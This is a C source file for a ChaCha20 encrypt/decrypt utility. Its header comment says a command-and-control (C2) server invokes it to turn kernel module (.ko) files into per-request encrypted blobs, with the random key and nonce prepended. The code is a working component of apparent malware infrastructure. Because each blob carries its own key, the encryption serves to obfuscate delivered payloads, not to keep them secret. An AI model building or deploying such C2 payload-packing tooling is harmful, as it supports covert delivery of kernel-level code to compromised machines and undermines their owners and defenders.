/* chacha_tool.c — encrypt/decrypt side of the shared impl.
 * Used by the C2 server (via subprocess) to produce per-request blobs.
 *
 *   enc:  chacha_tool enc  <in.ko  >out.blob   (random key+nonce prepended)
 *   dec:  chacha_tool dec  <in.blob >out.ko    (for verification/tests)
 *
 * Blob layout: [32B key][12B nonce][ciphertext]
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>

void chacha20_xor(uint8_t *buf, size_t len,
                  const uint8_t key[32], const uint8_t nonce[12],
                  uint32_t counter);

static uint8_t *read_all(size_t *n)
{
    size_t cap = 1 << 20, len = 0;
    uint8_t *buf = malloc(cap);
    ssize_t r;
    while ((r = read(0, buf + len, cap - len)) > 0) {
        len += (size_t)r;
        if (len == cap) {
            cap *= 2;
            uint8_t *nb = realloc(buf, cap);
            if (!nb) { perror("realloc"); exit(1); }
            buf = nb;
        }
    }
    *n = len;
    return buf;
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "usage: %s enc|dec\n", argv[0]);
        return 1;
    }

    if (strcmp(argv[1], "enc") == 0) {
        size_t n;
        uint8_t *data = read_all(&n);
        uint8_t key[32], nonce[12];

        int fd = open("/dev/urandom", O_RDONLY);
        if (fd < 0) { perror("urandom"); return 1; }
        if (read(fd, key, 32) != 32 || read(fd, nonce, 12) != 12) {
            perror("read urandom"); return 1;
        }
        close(fd);

        chacha20_xor(data, n, key, nonce, 1);

        if (write(1, key, 32) != 32) return 1;
        if (write(1, nonce, 12) != 12) return 1;
        size_t off = 0;
        while (off < n) {
            ssize_t w = write(1, data + off, n - off);
            if (w <= 0) return 1;
            off += (size_t)w;
        }
        return 0;
    }

    if (strcmp(argv[1], "dec") == 0) {
        size_t n;
        uint8_t *blob = read_all(&n);
        if (n < 44) { fprintf(stderr, "blob too short\n"); return 1; }
        uint8_t *key = blob, *nonce = blob + 32, *ct = blob + 44;
        chacha20_xor(ct, n - 44, key, nonce, 1);
        size_t off = 0;
        while (off < n - 44) {
            ssize_t w = write(1, ct + off, n - 44 - off);
            if (w <= 0) return 1;
            off += (size_t)w;
        }
        return 0;
    }

    return 1;
}
